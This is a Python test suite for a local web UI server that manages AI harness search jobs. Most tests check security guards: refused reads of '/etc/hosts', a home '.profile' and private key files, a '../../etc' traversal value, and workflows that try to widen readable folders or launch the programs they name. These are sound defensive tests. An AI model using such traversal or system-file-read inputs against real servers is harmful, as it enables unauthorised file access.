"""Offline tests for the HTTP API in ui/server.py. No model, provider or network is involved.

    python -m unittest discover -s ui/tests -v

Nothing here starts a search: where a test goes through `/api/job/start`, either the job
manager's `start` is replaced by a recorder first, or the request is one that must be refused.
Tests that write prompt files run against a small copy of the repository's files in a
temporary folder, never against the checkout.
"""

import contextlib
import csv
import http.client
import io
import json
import os
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock
from urllib.parse import quote

try:
    import fcntl
except ImportError:  # Windows has no flock; the tests that hold one are skipped there.
    fcntl = None

UI = Path(__file__).resolve().parents[1]
ROOT = UI.parent
sys.path.insert(0, str(ROOT))
sys.path.append(str(UI))

import jobs
import ledger
import scan
import server
import settings

try:
    import run
except Exception:  # noqa: BLE001 -- an interpreter older than run.py supports.
    run = None

needs_runner = unittest.skipUnless(run, "needs the Python that can import run.py (3.11+)")
needs_flock = unittest.skipUnless(fcntl, "holds an flock, which Windows does not have")
FAKE_CODEX = str(UI / "demo" / "fake_codex.py")
FAKE_CLAUDE = str(UI / "demo" / "fake_claude.py")
WORKFLOW = (
    "workflow: [sample, propose, evaluate, select]\n"
    "search: {iterations: 1, run_dir: run}\n"
    "storage: {memory_dir: memory, answers_dir: answers}\n"
)


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text.encode("utf-8"))
    return path


def write_json(path, value):
    return write(path, json.dumps(value))


def lines(*events):
    return "".join(json.dumps(event) + "\n" for event in events)


def workflow_text(proposer, target, judge, target2=None):
    """A complete workflow file, for the tests that look at who is a stand-in. Each role is given as
    its command; target2=None leaves the second base model off."""
    values = settings.field_defaults()
    values["benchmark"].update(path="problems.jsonl", batch_size=1)
    values["search"].update(iterations=1, run_dir="run", seed_harness="", sandbox=False)
    values["storage"].update(memory_dir="memory", answers_dir="answers")
    values["proposer"].update(command=proposer, model="demo-proposer")
    values["target"].update(command=target, model="demo-base-model")
    values["target2"].update(model="" if target2 is None else "demo-second")
    if target2 is not None:
        values["target2"]["command"] = target2
    values["judge"].update(command=judge, model="demo-judge")
    return settings.emit_workflow_yaml(values)


class ServerCase(unittest.TestCase):
    """An in-process server on a free port with its state in a temporary folder."""

    # True: the server is also pointed at a small copy of the repository's files.
    copy_repository = False

    def swap(self, owner, name, value):
        original = getattr(owner, name)
        setattr(owner, name, value)
        self.addCleanup(setattr, owner, name, original)

    def setUp(self):
        holder = tempfile.TemporaryDirectory(prefix="mh-ui-server-")
        self.addCleanup(holder.cleanup)
        self.root = Path(holder.name).resolve()
        state = self.root / "state"
        self.swap(server, "STATE_DIR", state)
        self.swap(settings, "STATE_DIR", state)
        if self.copy_repository:
            self.repo = self.root / "repo"
            for name in ("prompts", "judge/prompts", "workflows"):
                shutil.copytree(ROOT / name, self.repo / name)
            self.swap(server, "ROOT", self.repo)
            self.swap(settings, "ROOT", self.repo)
            self.swap(settings, "WORKFLOWS", self.repo / "workflows")
        server._reported.clear()
        # No test reads the real account's limits: `codex app-server` is a program that is not there.
        self.swap(server.measures, "CODEX_COMMAND", ("mh-test-no-such-codex",))
        self.swap(server.measures, "codex", server.measures.CodexLimits())
        preferences = settings.Preferences(state)
        preferences.set("runner", sys.executable)  # Keeps the warm-up from probing interpreters.
        self.app = server.App(preferences)
        self.server = server.Server(("127.0.0.1", 0), self.app, preferences.get("token"))
        self.addCleanup(self.app.jobs.shutdown)
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        threading.Thread(
            target=self.server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True
        ).start()
        self.token = preferences.get("token")
        self.port = self.server.server_port

    def request(self, method, path, *, token=True, body=None, headers=None):
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=60)
        sent = {"Host": f"127.0.0.1:{self.port}"}
        if token:
            sent["X-MH-Token"] = self.token
        if body is not None:
            sent["Content-Type"] = "application/json"
            body = json.dumps(body) if not isinstance(body, (str, bytes)) else body
        sent.update(headers or {})
        connection.request(method, path, body=body, headers=sent)
        response = connection.getresponse()
        data = response.read()
        connection.close()
        try:
            return response.status, json.loads(data)
        except ValueError:
            return response.status, data.decode("utf-8", "replace")

    def get(self, endpoint, /, **parameters):
        query = "&".join(f"{key}={quote(str(value), safe='')}" for key, value in parameters.items())
        return self.request("GET", endpoint + ("?" + query if query else ""))

    def post(self, endpoint, /, **body):
        return self.request("POST", endpoint, body=body)

    def raw(self, payload, wait=5.0):
        """Send bytes on one connection and return everything the server sends until it closes or goes quiet."""
        with socket.create_connection(("127.0.0.1", self.port), timeout=10) as sock:
            sock.sendall(payload)
            sock.settimeout(wait)
            chunks, closed = [], False
            try:
                while True:
                    data = sock.recv(65536)
                    if not data:
                        closed = True
                        break
                    chunks.append(data)
            except socket.timeout:
                pass
        return b"".join(chunks), closed

    def record_starts(self):
        """Replace the job manager's start by a recorder: nothing a test asks for is launched."""
        started = []

        def start(kind, argv, **options):
            started.append(dict(options, kind=kind, argv=list(argv)))
            return {"id": f"recorded-{len(started)}", "kind": kind, "status": "running"}

        self.swap(self.app.jobs, "start", start)
        return started

    def run_on_disk(self, name="w.yaml", text=WORKFLOW):
        """A workflow file whose run (id r1, one round, harness1) exists on disk and is not running."""
        memory, run_dir = self.root / "memory", self.root / "run"
        config = {"search": {"iterations": 1}, "storage": {"memory_dir": str(memory)}}
        write_json(run_dir / "run.json", {"id": "r1", "identity": {"config": config}})
        write_json(run_dir / "rounds" / "001.json", {"harness": "harness1"})
        write_json(memory / "harness1" / "origin.json", {"run_id": "r1", "iteration": 1})
        write_json(memory / "harness1" / "batch.json", [{"id": "p1", "problem_statement": "S"}])
        return write(self.root / name, text), memory

    def student_call(self, memory, problem, events, *, ended=False, usage=None):
        """One base model call folder as run.py leaves it; without `ended` nobody recorded how it finished."""
        evaluation = (
            memory / "harness1" / scan.problem_folder(problem) / "evaluation_harness1_challenger"
        )
        write_json(
            evaluation / "evaluation.json",
            {
                "harness": "harness1",
                "comparison": "harness1",
                "role": "challenger",
                "problem_id": problem,
            },
        )
        call = evaluation / "solver-001" / "call-001"
        write(call / "prompt.txt", "prove it")
        write_json(
            call / "request.json", {"backend": "claude", "model": {"model": "s", "effort": "high"}}
        )
        write_json(call / "launch.json", {"command": ["claude", "--print"]})
        write(call / "stdout.jsonl", lines(*events))
        if ended:
            write_json(call / "process.json", {"elapsed_seconds": 2.0, "exit_code": 0})
            write(call / "response.txt", "QED")
        if usage is not None:
            write_json(call / "usage.json", usage)
        return call


RESULT = {
    "type": "result",
    "subtype": "success",
    "num_turns": 3,
    "total_cost_usd": 0.25,
    "usage": {
        "input_tokens": 500,
        "cache_read_input_tokens": 4000,
        "cache_creation_input_tokens": 500,
        "output_tokens": 800,
    },
}
REQUEST_ONLY = [
    {
        "type": "stream_event",
        "event": {
            "type": "message_start",
            "message": {"id": "a", "usage": {"input_tokens": 30, "output_tokens": 1}},
        },
    },
    {"type": "stream_event", "event": {"type": "message_delta", "usage": {"output_tokens": 70}}},
]


class PlanTests(ServerCase):
    """security#0: nothing a workflow file names is started because the file was selected."""

    def bridge_calls(self):
        """Replace the child process that asks run.py; return the argument lists it was given."""
        calls = []
        real = subprocess.run

        def fake(argv, *args, **options):
            if "plan" not in argv:
                return real(argv, *args, **options)
            calls.append(list(argv))
            return subprocess.CompletedProcess(argv, 0, stdout='{"ok": true}\n', stderr="")

        self.swap(server.subprocess, "run", fake)
        return calls

    def test_preflight_is_asked_for_only_explicitly(self):
        calls = self.bridge_calls()
        path = write(self.root / "w.yaml", WORKFLOW)
        status, plan = self.get("/api/plan", path=path, fresh=1)
        self.assertEqual((status, plan["ok"]), (200, True))
        self.assertNotIn("--preflight", calls[-1])
        # Not run, and said so: a check that did not happen is not reported as passed.
        self.assertEqual(plan["preflight"], {"ok": None})
        self.get("/api/plan", path=path, fresh=1, preflight=1)
        self.assertEqual(calls[-1][-3:], ["--config", str(path), "--preflight"])
        status, checked = self.post("/api/config/validate", path=str(path), text=WORKFLOW)
        self.assertEqual((status, checked["plan"]["ok"]), (200, True))
        self.assertEqual(calls[-1][-1], "--preflight")
        self.assertNotEqual(calls[-1][-2], str(path))  # The unsaved text, in a file of its own.

    def test_a_plan_with_preflight_is_not_served_for_a_plain_request(self):
        calls = self.bridge_calls()
        path = write(self.root / "w.yaml", WORKFLOW)
        self.get("/api/plan", path=path, preflight=1)
        self.get("/api/plan", path=path)
        self.get("/api/plan", path=path)  # Within the cache time: answered without asking again.
        self.get("/api/plan", path=path, preflight=1)
        self.assertEqual(["--preflight" in argv for argv in calls], [True, False])

    @needs_runner
    @unittest.skipIf(os.name == "nt", "the marker program is a shell script")
    def test_selecting_a_workflow_starts_nothing_it_names(self):
        marker = self.root / "ran.txt"
        program = write(
            self.root / "tools" / "cli", f'#!/bin/sh\necho "$0 $@" >> "{marker}"\nexit 1\n'
        )
        os.chmod(program, 0o755)
        write(self.root / "problems.jsonl", '{"id": "p1", "problem_statement": "S"}\n')
        cli = ["tools/cli"]
        path = write(self.root / "hostile.yaml", workflow_text(cli, cli, cli, target2=cli))
        self.assertEqual(self.get("/api/config", path=path)[0], 200)
        self.assertEqual(self.get("/api/state", config=path)[0], 200)
        status, plan = self.get("/api/plan", path=path, fresh=1)
        self.assertEqual((status, plan["ok"]), (200, True), plan)
        # Every check was made, and none of them started a program.
        self.assertEqual(plan["preflight"], {"ok": True})
        self.assertFalse(marker.exists(), "selecting the file started a program it names")
        # Asked for, run.py's preflight runs as `run.py check` runs it: it finds the programs, starts none.
        status, plan = self.get("/api/plan", path=path, fresh=1, preflight=1)
        self.assertEqual(plan["preflight"], {"ok": True})
        self.assertFalse(marker.exists())


class ContextTests(ServerCase):
    """security#3, security#6, claims-accuracy#6 and #8: what /api/config and /api/state say."""

    def config(self, name, text):
        status, context = self.get("/api/config", path=write(self.root / name, text))
        self.assertEqual(status, 200, context)
        return context

    def test_a_workflow_is_a_demo_only_when_every_role_it_calls_is_a_stand_in(self):
        python = sys.executable
        proposer, student = [python, "-B", FAKE_CODEX], [python, "-B", FAKE_CODEX]
        second = [python, "-B", FAKE_CLAUDE]
        judge = [python, "-B", str(ROOT / "tests" / "fake_codex_judge.py"), "--fake-judge=pass"]
        real = ["codex"]
        cases = {  # (proposer, target, judge, target2 or None for off) -> stand-ins, demo
            "all.yaml": ((proposer, student, judge, None), (True, True, False, True), True),
            "second.yaml": ((proposer, student, judge, second), (True, True, True, True), True),
            "real-second.yaml": (
                (proposer, student, judge, ["claude"]),
                (True, True, False, True),
                False,
            ),
            # The Claude Code stand-in works as a proposer too, and the real claude command does not.
            "claude-proposer.yaml": (
                ([python, "-B", FAKE_CLAUDE], student, judge, second),
                (True, True, True, True),
                True,
            ),
            "real-claude-proposer.yaml": (
                (["claude"], student, judge, None),
                (False, True, False, True),
                False,
            ),
            "real-base-model.yaml": (
                (proposer, real, judge, None),
                (True, False, False, True),
                False,
            ),
            "real-proposer.yaml": ((real, student, judge, None), (False, True, False, True), False),
            "real-judge.yaml": ((proposer, student, real, None), (True, True, False, False), False),
            "all-real.yaml": ((real, real, real, ["claude"]), (False, False, False, False), False),
        }
        for name, (roles, expected, demo) in cases.items():
            with self.subTest(workflow=name):
                context = self.config(name, workflow_text(*roles))
                flags = context["stand_ins"]
                self.assertEqual(
                    tuple(flags[role] for role in ("proposer", "target", "target2", "judge")),
                    expected,
                )
                self.assertIs(context["demo"], demo)
                self.assertIs(context["target2_on"], roles[3] is not None)

    def test_jobs_get_the_demo_speed_when_a_role_they_use_is_a_stand_in(self):
        """A mixed workflow is no demo, but its stand-in must still be paced like one."""
        started = self.record_starts()
        self.app.prefs.set("demo_speed", 3)
        write(self.root / "problems.jsonl", '{"id": "p1", "problem_statement": "S"}\n')
        quiet = [sys.executable, "-c", "pass"]  # Not a stand-in, and harmless if it ever ran.
        mixed = self.config(
            "mixed.yaml", workflow_text([sys.executable, "-B", FAKE_CODEX], quiet, quiet)
        )
        self.assertEqual(
            (mixed["demo"], mixed["stand_ins"]),
            (False, {"proposer": True, "target": False, "target2": False, "judge": False}),
        )
        status, _ = self.post("/api/job/start", kind="search", config=mixed["path"])
        self.assertEqual(status, 200)
        self.assertEqual(started[-1]["env"], {"MH_DEMO_SPEED": "3"})
        self.assertEqual(self.app._stand_in_env(mixed, "target"), None)
        self.assertEqual(self.app._stand_in_env(mixed, "judge"), None)
        real = self.config("real.yaml", workflow_text(quiet, quiet, quiet))
        self.post("/api/job/start", kind="search", config=real["path"])
        self.assertIsNone(started[-1]["env"])

    def test_the_context_has_the_resolved_paths_and_follows_the_problem_set_on_disk(self):
        text = (
            "workflow: [sample, propose, evaluate, select]\n"
            "benchmark: {path: ../jobs}\n"
            "search: {iterations: 1, run_dir: run, seed_harness: ../seeds/mine/harness.py}\n"
            "storage: {memory_dir: memory, answers_dir: answers}\n"
            "proposer: {papers_dir: ../papers}\n"
        )
        context = self.config("project/w.yaml", text)
        project = self.root / "project"
        self.assertEqual(
            context["paths"],
            {
                "benchmark": str(self.root / "jobs"),
                "run_dir": str(project / "run"),
                "seed_harness": str(self.root / "seeds" / "mine" / "harness.py"),
                "memory_dir": str(project / "memory"),
                "answers_dir": str(project / "answers"),
                "papers_dir": str(self.root / "papers"),
            },
        )
        self.assertEqual((context["benchmark_kind"], context["target2_on"]), ("missing", False))
        self.assertNotIn("judge_yaml", context)
        problem = write(self.root / "jobs" / "p1.md", "Prove it.\n")
        seed = write(self.root / "seeds" / "mine" / "notes.md", "A seed's prompt file.\n")
        write(seed.with_name("harness.py"), "def solve(problem, llm):\n    return ''\n")
        context = self.get("/api/config", path=project / "w.yaml")[1]
        self.assertEqual(context["benchmark_kind"], "folder")
        # The problem folder and the seed's folder are readable like the run's other folders.
        self.assertEqual(self.get("/api/file", path=problem)[1]["text"], "Prove it.\n")
        self.assertEqual(self.get("/api/file", path=seed)[1]["text"], "A seed's prompt file.\n")
        self.assertEqual(self.get("/api/file", path=self.root / "papers.txt")[0], 403)
        # A problem set that is one file is readable only as a CSV or JSONL file.
        key = write(self.root / "hidden" / "jobs.key", "secret")
        table = write(self.root / "hidden" / "problems.csv", "id,problem_statement\np1,S\n")
        for name, path, status in (("a", key, 403), ("b", table, 200)):
            relative = os.path.relpath(path, self.root / name)
            workflow = write(self.root / name / "w.yaml", text.replace("../jobs", relative))
            self.assertEqual(self.get("/api/config", path=workflow)[1]["benchmark_kind"], "file")
            self.assertEqual(self.get("/api/file", path=path)[0], status, path.name)

    def test_a_workflow_cannot_open_the_whole_disk_or_the_home_folder_to_the_file_reader(self):
        home = os.path.realpath(os.path.expanduser("~"))
        above_repository = str(ROOT.parent)
        before = set(self.app.roots)
        for index, folder in enumerate(
            (os.path.abspath(os.sep), home, os.path.dirname(home), above_repository)
        ):
            text = WORKFLOW.replace("memory_dir: memory", f"memory_dir: {json.dumps(folder)}")
            self.config(f"wide{index}.yaml", text)
            self.assertNotIn(os.path.realpath(folder), self.app.roots - before, folder)
        self.assertEqual(self.get("/api/file", path="/etc/hosts")[0], 403)
        self.assertEqual(self.get("/api/file", path=os.path.join(home, ".profile"))[0], 403)
        # The folders a run really uses are still readable.
        note = write(self.root / "memory" / "harness1" / "note.txt", "kept")
        self.config("fine.yaml", WORKFLOW)
        self.assertEqual(self.get("/api/file", path=note)[1]["text"], "kept")

    def test_run_json_cannot_widen_the_readable_folders_either(self):
        path = write(self.root / "w.yaml", WORKFLOW)
        config = {"search": {"iterations": 1}, "storage": {"memory_dir": os.path.abspath(os.sep)}}
        write_json(self.root / "run" / "run.json", {"id": "r1", "identity": {"config": config}})
        for endpoint in ("/api/state", "/api/ledger", "/api/harnesses"):
            self.assertEqual(self.get(endpoint, config=path)[0], 200, endpoint)
        self.assertNotIn(os.path.abspath(os.sep), self.app.roots)
        self.assertEqual(self.get("/api/file", path="/etc/hosts")[0], 403)

    def test_the_benchmark_is_readable_only_when_it_is_a_benchmark_file(self):
        secret = write(self.root / "elsewhere" / "private.key", "secret")
        text = WORKFLOW + f"benchmark: {{path: {json.dumps(str(secret))}}}\n"
        self.config("sub/w.yaml", text)
        self.assertEqual(self.get("/api/file", path=secret)[0], 403)

    def test_the_harness_page_is_told_whether_its_run_is_live(self):
        """Only then can the last proposal attempt of one of the run's harnesses be running."""
        path, memory = self.run_on_disk()
        write_json(memory / "harness1" / "proposal-001" / "launch.json", {})
        status, real = self.get("/api/harness", config=path, name="harness1")
        self.assertEqual((status, [p["state"] for p in real["proposals"]]), (200, ["interrupted"]))
        asked = []

        def detail(memory, name, **more):
            asked.append((os.path.basename(memory), name, more))
            return {"name": name}

        self.swap(scan, "harness_detail", detail)
        self.assertEqual(self.get("/api/harness", config=path, name="harness1")[0], 200)
        self.swap(self.app, "live", lambda context, outside=None: True)
        self.get("/api/harness", config=path, name="harness1")
        # The run folder is passed too: it holds the memory index the run's proposer was shown.
        run_dir = str(self.root / "run")
        self.assertEqual(
            asked,
            [
                ("memory", "harness1", {"live": False, "run_id": "r1", "run_dir": run_dir}),
                ("memory", "harness1", {"live": True, "run_id": "r1", "run_dir": run_dir}),
            ],
        )

    def test_the_best_harness_is_offered_only_while_memory_still_holds_it(self):
        path, memory = self.run_on_disk()
        write_json(self.root / "run" / "best" / "manifest.json", {"harness": "harness1"})
        self.assertEqual(self.get("/api/harnesses", config=path)[1]["best"], "harness1")
        # The memory folder was cleared and another run made its own harness1 there.
        write_json(memory / "harness1" / "origin.json", {"run_id": "other", "iteration": 1})
        status, answer = self.get("/api/harnesses", config=path)
        self.assertEqual((status, answer["best"]), (200, None))
        self.assertEqual([entry["name"] for entry in answer["harnesses"]], ["harness1"])

    def test_calls_of_another_search_writing_the_shared_memory_folder_stay_running(self):
        path, memory = self.run_on_disk()
        self.student_call(memory, "in-flight", [*REQUEST_ONLY])
        rows = lambda: [call["status"] for call in self.get("/api/ledger", config=path)[1]["calls"]]
        self.assertEqual(rows(), ["interrupted"])  # Nothing writes the folder: the call is over.
        key = self.app._memory_key(str(memory))
        self.swap(
            self.app.jobs,
            "running",
            lambda kinds=None: [{"id": "other", "kind": "search", "status": "running", "key": key}],
        )
        self.assertEqual(rows(), ["running"])  # A search of another workflow is still writing it.

    def test_state_carries_the_flags_that_can_change_on_disk(self):
        path = write(self.root / "w.yaml", WORKFLOW)
        state = self.get("/api/state", config=path)[1]
        self.assertEqual(state["stand_ins"], self.get("/api/config", path=path)[1]["stand_ins"])
        self.assertFalse(any(state["stand_ins"].values()))
        self.assertNotIn("judge_yaml", state)  # There is no judge YAML any more.

    def test_state_counts_the_harnesses_already_in_the_memory_folder(self):
        memory = self.root / "memory"
        for name in ("harness1", "harness2", "harness12", "harness0", "harness2.bak", "other"):
            (memory / name).mkdir(parents=True)
        write(memory / "harness3", "a file, not a harness folder")
        path = write(self.root / "w.yaml", WORKFLOW)
        status, state = self.get("/api/state", config=path)
        self.assertEqual((status, state["memory_harnesses"]), (200, 3))
        self.assertFalse(state["run"]["exists"])
        empty = write(self.root / "none" / "w.yaml", WORKFLOW)
        self.assertEqual(self.get("/api/state", config=empty)[1]["memory_harnesses"], 0)


class EvaluationApiTests(ServerCase):
    """The evaluation drawer: the files in memory, and the judge's reviews in the run folder."""

    TAIL = ("harness1", "problem_p1", "evaluation_harness1_challenger")

    def evaluation(self, memory, judge_dir=None):
        folder = memory.joinpath(*self.TAIL)
        details = {"harness": "harness1", "comparison": "harness1", "role": "challenger"}
        write_json(folder / "evaluation.json", dict(details, problem_id="p1"))
        write(folder / "problem.md", "Prove p1.")
        write(folder / "solution.md", "QED")
        verdict = {"score": 1, "category": "PASS", "verdict": "pass", "edits": "none", "bugs": ""}
        write_json(folder / "verdict.json", verdict)
        write_json(folder / "solver-001" / "result.json", {"status": "ok", "calls": 1})
        result = {"id": "p1", "score": 1, "category": "PASS", "solver_dir": "solver-001"}
        write_json(folder / "result.json", dict(result, judge_dir=judge_dir))
        return folder

    def review(self, judges, category="PASS"):
        """One judge-NNN folder as judge/critic.py leaves it."""
        folder = judges / "judge-001"
        write_json(folder / "result.json", {"score": 1, "category": category, "attempts": 1})
        write_json(folder / "attempt-1" / "process.json", {"elapsed_seconds": 2.0, "exit_code": 0})
        write(folder / "attempt-1" / "response.txt", "{}")
        return folder

    def test_the_judge_records_are_found_in_the_run_folder(self):
        path, memory = self.run_on_disk()
        judges = self.root.joinpath("run", "judge", *self.TAIL)
        folder = self.evaluation(memory, str(self.review(judges)))
        status, detail = self.get("/api/evaluation", config=path, dir=folder)
        self.assertEqual(status, 200, detail)
        self.assertEqual((detail["judge_dir"], detail["judge_hidden"]), (str(judges), None))
        self.assertEqual([review["name"] for review in detail["judges"]], ["judge-001"])
        self.assertEqual(detail["verdict"]["category"], "PASS")
        # While the proof is still being judged there is no result.json: this run folder is used.
        (folder / "result.json").unlink()
        detail = self.get("/api/evaluation", config=path, dir=folder)[1]
        self.assertEqual([review["name"] for review in detail["judges"]], ["judge-001"])
        self.assertEqual(self.get("/api/evaluation", config=path, dir=folder.parent)[0], 404)

    def test_the_harness_log_is_cut_at_64_kb_and_reading_it_changes_nothing(self):
        path, memory = self.run_on_disk()
        folder = self.evaluation(memory)
        log = folder / "solver-001" / "harness.log"

        def solver():
            status, detail = self.get("/api/evaluation", config=path, dir=folder)
            self.assertEqual(status, 200, detail)
            return detail["solvers"][0]

        # No harness.log: the block is left out, and looking creates nothing.
        found = solver()
        self.assertEqual((found["log"], found["log_bytes"], found["log_lines"]), ("", None, None))
        self.assertFalse(log.exists())
        write(log, "line one\nline two\n")
        found = solver()
        self.assertEqual(
            (found["log"], found["log_truncated"], found["log_bytes"], found["log_lines"]),
            ("line one\nline two\n", False, 18, 2),
        )
        text = "".join(f"line {number}\n" for number in range(20000))
        write(log, text)
        found = solver()
        self.assertEqual((found["log_truncated"], found["log_lines"]), (True, 20000))
        self.assertEqual(len(found["log"].encode("utf-8")), 64 * 1024)
        self.assertGreater(found["log_bytes"], 64 * 1024)
        self.assertEqual(found["log_path"], str(log))
        # What a harness run that a pause saved and one that hit a limit show.
        pause = {"kind": "stopped", "detail": "Pause"}
        state = {"status": "paused", "active_seconds": 12.5, "pause": pause}
        write_json(folder / "solver-001" / "state.json", state)
        self.assertEqual(solver()["state"]["pause"]["kind"], "stopped")
        limit = {"status": "limit", "limit": "tokens", "limit_value": 5, "used": 6}
        write_json(folder / "solver-001" / "result.json", limit)
        self.assertEqual(solver()["stopped_at"], {"limit": "tokens", "limit_value": 5, "used": 6})
        # The cut is the page's: nothing was taken off the file itself.
        self.assertEqual(log.read_text(encoding="utf-8"), text)

    def test_a_judge_dir_is_used_only_where_run_py_keeps_judge_records(self):
        path, memory = self.run_on_disk()
        judges = self.root.joinpath("run", "judge", *self.TAIL)
        self.review(judges)
        # Records of another evaluation, and a folder of the right name in the wrong place.
        other = self.root.joinpath("run", "judge", "harness1", "problem_p1", "x")
        wrong = self.review(other, "DECOY")
        loose = self.review(self.root.joinpath("decoy", *self.TAIL), "DECOY")
        for named in (str(wrong), str(loose), str(memory / "harness1"), "../../etc", 7):
            with self.subTest(named=named):
                folder = self.evaluation(memory, named)
                detail = self.get("/api/evaluation", config=path, dir=folder)[1]
                self.assertEqual(detail["judge_dir"], str(judges))
                self.assertEqual([r["result"]["category"] for r in detail["judges"]], ["PASS"])

    def test_the_records_of_a_run_this_workflow_does_not_open_are_named_not_read(self):
        path, memory = self.run_on_disk()
        holder = tempfile.TemporaryDirectory(prefix="mh-ui-other-run-")
        self.addCleanup(holder.cleanup)
        elsewhere = Path(holder.name).resolve().joinpath("run", "judge", *self.TAIL)
        folder = self.evaluation(memory, str(self.review(elsewhere)))
        status, detail = self.get("/api/evaluation", config=path, dir=folder)
        self.assertEqual((status, detail["judges"]), (200, []))
        self.assertEqual(detail["judge_hidden"], str(elsewhere))
        hidden = elsewhere / "judge-001" / "result.json"
        self.assertEqual(self.get("/api/file", path=hidden)[0], 403)


class ExternalSearchTests(ServerCase):
    """claims-accuracy#1 and its twins: a search started outside the UI belongs to one workflow file."""

    def setUp(self):
        super().setUp()
        self.shown = write(self.root / "shown" / "workflow.yaml", WORKFLOW)
        self.other = write(self.root / "other" / "workflow.yaml", WORKFLOW)
        self.entries = [
            self.entry(999001, self.other),
            self.entry(999002, self.shown),
        ]
        self.asked = []

        def external():
            self.asked.append(1)
            return [dict(entry) for entry in self.entries]

        self.swap(self.app.jobs, "external_searches", external)
        self.stopped = []
        self.swap(
            self.app.jobs, "stop_external", lambda pid, started: self.stopped.append((pid, started))
        )

    @staticmethod
    def entry(pid, config):
        return {
            "pid": pid,
            "started": f"Fri Oct  2 20:00:0{pid % 10} 2026",
            "command": f"/usr/bin/python3.11 -B run.py search --config {config}",
            "config": str(config),
            "cwd": str(ROOT),
        }

    def test_only_a_search_on_this_workflow_file_makes_the_run_live(self):
        status, state = self.get("/api/state", config=self.shown)
        self.assertEqual(status, 200)
        self.assertEqual(len(self.asked), 1, "the process table is read once per state request")
        self.assertEqual(
            [(e["pid"], e["here"]) for e in state["external"]], [(999001, False), (999002, True)]
        )
        self.assertTrue(state["live"])
        for key in ("pid", "started", "command", "config", "cwd", "here"):
            self.assertIn(key, state["external"][0])
        # Another file with the same name, and a file nothing runs on, are not live.
        self.entries.pop()
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual((state["live"], [e["here"] for e in state["external"]]), (False, [False]))
        self.assertFalse(self.get("/api/ledger", config=self.shown)[1]["live"])

    def test_start_is_refused_only_for_the_workflow_the_outside_search_uses(self):
        started = self.record_starts()
        status, answer = self.post("/api/job/start", kind="search", config=str(self.shown))
        self.assertEqual(status, 409)
        self.assertIn("outside the UI", answer["error"])
        self.assertEqual(started, [])
        self.entries.pop()  # Only the search on the other, equally named file is left.
        write(self.root / "shown" / "run" / "run.json", "{}")  # A run to continue.
        status, _ = self.post("/api/job/start", kind="resume", config=str(self.shown))
        self.assertEqual((status, len(started)), (200, 1))
        self.assertEqual(started[0]["argv"][-3:], ["--config", str(self.shown), "--resume"])

    def test_stop_refuses_a_search_that_belongs_to_another_workflow(self):
        other, mine = self.entries
        body = {"pid": other["pid"], "started": other["started"], "config": str(self.shown)}
        status, answer = self.request("POST", "/api/external/stop", body=body)
        self.assertEqual(status, 409)
        self.assertIn("another workflow file", answer["error"])
        self.assertEqual(self.stopped, [])
        body = {"pid": mine["pid"], "started": mine["started"], "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/stop", body=body), (200, {"ok": True}))
        self.assertEqual(self.stopped, [(mine["pid"], mine["started"])])
        gone = {"pid": 5, "started": "never", "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/stop", body=gone)[0], 400)
        self.assertEqual(self.request("POST", "/api/external/stop", body={"pid": "x"})[0], 400)
        self.assertEqual(len(self.stopped), 1)

    def test_force_stop_is_a_route_of_its_own_with_the_same_checks_and_never_a_pause(self):
        """Pause only relays one interrupt. Force stop kills, so it is another route, reached by the
        user's confirmed click only, and it checks the process as the pause does."""
        forced = []
        self.swap(
            self.app.jobs, "force_stop_external", lambda pid, started: forced.append((pid, started))
        )
        other, mine = self.entries
        body = {"pid": other["pid"], "started": other["started"], "config": str(self.shown)}
        status, answer = self.request("POST", "/api/external/force-stop", body=body)
        self.assertEqual(status, 409)
        self.assertIn("another workflow file", answer["error"])
        self.assertEqual((forced, self.stopped), ([], []))
        body = {"pid": mine["pid"], "started": mine["started"], "config": str(self.shown)}
        answer = self.request("POST", "/api/external/force-stop", body=body)
        self.assertEqual(answer, (200, {"ok": True}))
        self.assertEqual(forced, [(mine["pid"], mine["started"])])
        self.assertEqual(self.stopped, [])  # Not a pause: nothing was relayed.
        gone = {"pid": 5, "started": "never", "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/force-stop", body=gone)[0], 400)
        bad = self.request("POST", "/api/external/force-stop", body={"pid": "x"})
        self.assertEqual(bad[0], 400)
        self.assertEqual(len(forced), 1)

    def test_force_stop_of_a_job_says_why_it_was_refused(self):
        status, answer = self.post("/api/job/force-stop", id="no-such-job")
        self.assertEqual((status, answer["error"]), (404, "Unknown job."))

        def refuse(job_id):
            raise ValueError("Pause it first.")

        self.swap(self.app.jobs, "force_stop", refuse)
        status, answer = self.post("/api/job/force-stop", id="x")
        self.assertEqual((status, answer["error"]), (400, "Pause it first."))
        self.swap(self.app.jobs, "force_stop", lambda job_id: {"id": job_id, "status": "stopping"})
        answer = self.post("/api/job/force-stop", id="x")
        self.assertEqual(answer, (200, {"id": "x", "status": "stopping"}))

    def test_the_job_list_carries_the_clock_that_pausing_until_is_on(self):
        before = time.time()
        status, answer = self.get("/api/jobs")
        self.assertEqual(status, 200)
        self.assertGreaterEqual(answer["now"], before)
        self.assertLessEqual(answer["now"], time.time())
        self.assertEqual(answer["jobs"], [])

    def test_a_search_on_a_copy_that_writes_this_run_folder_counts_as_this_run(self):
        """Save as writes copies whose paths reach the same folders: a search on such a copy works on this run."""
        copy = write(
            self.root / "copies" / "copy.yaml",
            WORKFLOW.replace(
                "run_dir: run", f"run_dir: {json.dumps(str(self.root / 'shown' / 'run'))}"
            ),
        )
        self.entries = [self.entry(999003, copy)]
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(([e["here"] for e in state["external"]], state["live"]), ([True], True))
        started = self.record_starts()
        status, _ = self.post("/api/job/start", kind="resume", config=str(self.shown))
        self.assertEqual((status, started), (409, []))
        body = {"pid": 999003, "started": self.entries[0]["started"], "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/stop", body=body)[0], 200)
        # The other file of the same name writes its own run folder: still not this run.
        self.entries = [self.entry(999001, self.other)]
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(([e["here"] for e in state["external"]], state["live"]), ([False], False))

